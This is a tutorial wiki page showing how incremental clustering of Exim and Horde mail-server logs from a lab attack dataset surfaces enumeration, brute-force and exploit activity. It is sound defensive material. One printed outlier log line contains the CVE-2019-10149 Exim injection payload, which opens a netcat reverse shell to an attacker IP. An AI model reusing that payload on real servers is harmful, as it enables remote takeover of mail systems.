In this wiki, two exemplary applications of incremental clustering are explored. The log data used for the demonstrations are from the Exim agent and Messages file collected at the _cup_ web server available in the AIT-LDSv1.1 (https://zenodo.org/record/4264796). The data sets involve several attacks with different manifestations, however, this chapter will especially focus on (i) the smtp-user-enum attack, where user accounts are enumerated using a list of common names, (ii) the Hydra brute-force login attack, (iii) the web mail exploit, where a web shell is uploaded on the web server (CVE-2019-9858), and (iv) the Exim service exploit, where an attacker gains root privileges (CVE-2019-10149). The purpose of incremental clustering as presented in this section is to give the analyst a better overview of the events by grouping, to identify clusters that are related to the attack steps, and especially recognize outliers, i.e., single lines that are very dissimilar to all other lines. Note that this section is interactive, i.e., readers are invited to reproduce, modify, and extend the described experiments on their own machines. The incremental clustering tool as well as sample log data, default configurations, and exemplary results are available online (https://github.com/ait-aecid/aecid-incremental-clustering).

## Exim Mainlog

The Exim Mainlog used in the following example contains 7343 log lines. Below is a small portion of these lines, and it is easy to see that several different events are occurring, each with a specific syntax. Looking through the lines makes it clear that lines that are logically associated with the same events adhere to the same syntax and share many common substrings, e.g., lines 1 and 5 below both represent incoming messages, and accordingly share the strings ``<=``, ``U=www-data``, ``P=local``, ``S=``, etc. Analogously, lines 2, 3, and 6 all refer to message deliveries and thus have a different set of common substrings as well as similar parameters.

### Try it out: Inspect Exim Mainlog file
Print the first 9 lines of the Exim Mainlog file using the command:
```
head -n 9 data/in/mainlog
```

and compare the syntaxes and similarities of the events.

```
1: 2020-02-29 00:03:40 1j7pbY-0008Ht-Oi <= kelsey@mail.cup.com U=www-data P=local S=2324 id=O82V79Bod2zWze3R@mail.cup.com
2: 2020-02-29 00:03:40 1j7pbY-0008Ht-Oi => latrice <latrice@mail.cup.com> R=local_user T=mail_spool
3: 2020-02-29 00:03:40 1j7pbY-0008Ht-Oi => maile <maile@mail.cup.com> R=local_user T=mail_spool
4: 2020-02-29 00:03:40 1j7pbY-0008Ht-Oi Completed
5: 2020-02-29 00:04:23 1j7pcF-0008Ic-AW <= karri@mail.cup.com U=www-data P=local S=1370 id=sDEhVuP5_htB0eUC@mail.cup.com
6: 2020-02-29 00:04:23 1j7pcF-0008Ic-AW => georgie <georgie@mail.cup.com> R=local_user T=mail_spool
7: 2020-02-29 00:04:23 1j7pcF-0008Ic-AW Completed
8: 2020-02-29 00:04:25 Start queue run: pid=31912
9: 2020-02-29 00:04:25 End queue run: pid=31912
```

The incremental clustering algorithm leverages string similarity metrics to assign the lines to groups. In particular, the clustering is based on (i) line lengths, (ii) common substrings, and (iii) string edit distance. The incremental clustering tool takes a single similarity threshold (parameter ``st`` in the configuration file) to perform these three checks sequentially. In addition, it is possible to set a parameter for the length of the timestamp at the beginning of each line (parameter ``timestamp_length``) that will be omitted from the similarity calculations. This is reasonable, because the timestamp does not contribute any event information, and randomly coinciding substrings (e.g., seconds of timestamps) should not influence the similarity scores.

Taking into account that the lines in the Exim Mainlog contain relatively long variable parts, e.g., message IDs and user names, this similarity threshold should not be set too high to avoid that log lines belonging to the same event end up in different clusters. Considering lines 1 and 5 without their timestamps, their lengths are 99 and 98 characters respectively, of which 57 are identical when variable tokens are removed. Accordingly, to ensure that these lines are added to the same cluster, the similarity threshold should not exceed $57/99, so approx 0.58$, and was thus set to 0.51 in the default configuration.

### Try it out: Run the incremental clustering tool on the Exim Mainlog file
Use the default settings to cluster the log lines contained in the Exim Mainlog. For this, first copy and review the default parameter settings using the commands:
```
cp configs/cluster_config_mainlog.py cluster_config.py
cat cluster_config.py
```
and start the incremental clustering procedure with:
```
python3 incremental_clustering.py
```
The script continuously prints the number of clusters found in the data and finally writes a human-readable file of all clusters and their members to disk. View this file using any editor, e.g.,
```
vim data/out/clusters.txt
```
A section of this file is shown below.


```
cluster representative: 1j7pbY-0008Ht-Oi => latrice <latrice@mail.cup.com> R=local_user T=mail_spool
size: 2383
  2020-02-29 00:03:40 1j7pbY-0008Ht-Oi => maile <maile@mail.cup.com> R=local_user T=mail_spool
  2020-02-29 00:04:23 1j7pcF-0008Ic-AW => georgie <georgie@mail.cup.com> R=local_user T=mail_spool
  ...
  
cluster representative: Start queue run: pid=31912
size: 596
  2020-02-29 00:04:25 End queue run: pid=31912
  2020-02-29 00:34:25 Start queue run: pid=32425
  2020-02-29 00:34:25 End queue run: pid=32425
  ...
  
cluster representative: VRFY failed for boyce@cup.com H=(x) [192.168.10.238]
size: 158
  2020-03-04 19:21:48 VRFY failed for terina@cup.com H=(x) [192.168.10.238]
  2020-03-04 19:21:48 VRFY failed for casey@cup.com H=(x) [192.168.10.238]
  ...
  
cluster representative: 1j9ZoZ-0002Jk-9W ** ${run{\x2fbin\x2fsh\t-c\t\x22nc\t-e\t\x2fbin\x2fsh\t192.168.10.238\t9963\x22}}@localhost: Too many "Received" headers - suspected mail loop
size: 1
```

Investigating the resulting clusters shows that all 7343 log lines were allocated to only 13 groups. Each group in the output file shows the cluster representative, i.e., the line that was used for comparison during clustering, the size of the cluster, and a list of all allocated lines, which can be disabled by setting the configuration parameter ``write_members = False``. For example, the first cluster from the example above shows that all 2383 message delivery log lines end up in the same group, followed by two sample members. In the second cluster, lines of types ``Start queue run`` and ``End queue run`` were grouped together. The third cluster is suspicious, because it contains 158 log lines that were all generated within a time window of only 10 seconds. Since almost all other clusters contain log lines that spread evenly over many days, an analyst should determine the source of this sudden peak of events. It turns out that these VRFY events were all generated during the smtp-user-enum attack. Finally, the last cluster only contains a single line. Such outliers are easily recognizable during clustering and typically indicate very unusual and potentially malicious system behavior. In this case, the line is indeed an anomaly as it contains injected code and is related to the Exim exploit.

### Try it out: Adjust the similarity threshold
As mentioned earlier, a similarity threshold of 0.51 causes that ``Start queue run`` and ``End queue run`` log lines end up in the same cluster. In order to separate these logs into two different clusters, the similarity threshold has to be increased. Open the configuration file:
```
vim cluster_config.py
```
and set:
```
st = 0.65
```
Then run the incremental clustering script as before and review the generated clusters. First, observe that the total number of clusters has increased from 13 to 31. The reason for this is that many lines did not reach the minimum similarity to be allocated to an existing cluster and thus formed new groups. Locating the clusters holding the ``Start queue run`` and ``End queue run`` log lines shows that separating the events was successful. However, increasing the similarity threshold also caused that other log lines that relate to the same event are scattered across several clusters, for example, 17 different clusters contain message delivery log lines. The reason for this is that some of these lines have IDs that make up a large part of the line. This adds a certain randomness that occasionally prevents that the minimum similarity score is reached, which leads to new clusters.

Further increasing the similarity score will yield even more clusters. Note that the clustering approach is incremental, i.e., each new log line is checked with all currently existing cluster representatives. When each new line forms a new cluster, the overall computation time thus increases exponentially. Accordingly, it is recommended to start experimenting with small similarity thresholds and slowly increase them to find the best fitting configuration for a particular data set. Do not hesitate to manually terminate the incremental clustering script in case that the runtime is too long, and reduce the threshold.

## Messages log file

The Messages log file mainly contains logs from the web application and the kernel, with a total of 34267 lines. Below is a shortened version of the first five lines from the log file. It is visible from the figure that beside some status information from the web mail service, e.g., logs that document successful user logins, the log file comprises a large number of error logs. Due to the configuration of the web server, these error logs also occur during normal behavior and thus make it difficult to manually analyze the log file. Clustering the log data alleviates this problem by grouping the frequently occurring lines in clusters and providing an improved overview of the diverse events, e.g., lines 3 and 5 are expected to end up in the same group.

```
1. Feb 29 00:00:12 mail-0 HORDE: [horde] Login success for karri to horde
2. Feb 29 00:00:14 mail-0 HORDE: [imp] Login success for karri
3. Feb 29 00:01:08 mail-0 HORDE: [nag] PHP ERROR: Declaration of Horde_Form_Type_country should be compatible with Horde_Form_Type_enum
4. Feb 29 00:01:08 mail-0 HORDE: [nag] PHP ERROR: Declaration of Nag_Form_Task should be compatible with Horde_Form::renderActive
5. Feb 29 00:01:10 mail-0 HORDE: [nag] PHP ERROR: Declaration of Horde_Form_Type_country should be compatible with Horde_Form_Type_enum
```

### Try it out: Run the incremental clustering tool on the Messages log file
In comparison to the Exim Mainlog file, log lines are less affected by random variables such as IDs, allowing higher similarity thresholds. The default threshold value is therefore selected as ``st = 0.6``. Copy and review the configuration with:
```
cp configs/cluster_config_messages.py cluster_config.py
cat cluster_config.py
```
Then, run the incremental clustering script using:
```
python3 incremental_clustering.py
```
Note that this file is larger than the Exim Mainlog file and also contains longer lines. Accordingly, more processing time is required to cluster the whole file. Once the script finishes, review the generated clusters with:
```
vim data/out/clusters.txt
```

Here are some exemplary clusters. 

```
cluster representative: mail-0 HORDE: [nag] PHP ERROR: Declaration of Horde_Form_Type_country should be compatible with Horde_Form_Type_enum
size: 12271
  Feb 29 00:01:10 mail-0 HORDE: [nag] PHP ERROR: Declaration of Horde_Form_Type_country should be compatible with Horde_Form_Type_enum
  Feb 29 00:01:27 mail-0 HORDE: [nag] PHP ERROR: Declaration of Horde_Form_Type_country should be compatible with Horde_Form_Type_enum
  ...

cluster representative: mail-0 HORDE: [imp] [login] Authentication failed.
size: 157
  Feb 29 08:25:28 mail-0 HORDE: [imp] [login] Authentication failed.
  Feb 29 15:23:08 mail-0 HORDE: [imp] [login] Authentication failed.
  ...

cluster representative: mail HORDE: [turba] PHP ERROR: finfo_file(): Empty filename or path
size: 1
```

Reviewing the generated clusters reveals several interesting properties of the log file. First, a majority of the lines in the Messages log file are PHP error logs. The first cluster shows one such large cluster that contains more than a third of the lines of the whole log file. The second cluster comprises logs that relate to failed login attempts. Inspecting this cluster closer shows a suspicious pattern: While there are typically at most 5 failed login attempts per day, at one point in time more than 100 failed logins occurred within a few minutes. This is an indicator for a brute-force attack, in particular, the Hydra attack. The third cluster is again an outlier that was caused as a by-product of the web mail exploit. Since this is one of many PHP error messages in this log file, an analyst could easily oversee this log line in the raw log output and without the application of the discussed analysis approach, even though its occurrence as an outlier is a useful indicator that the system behavior changed at this point.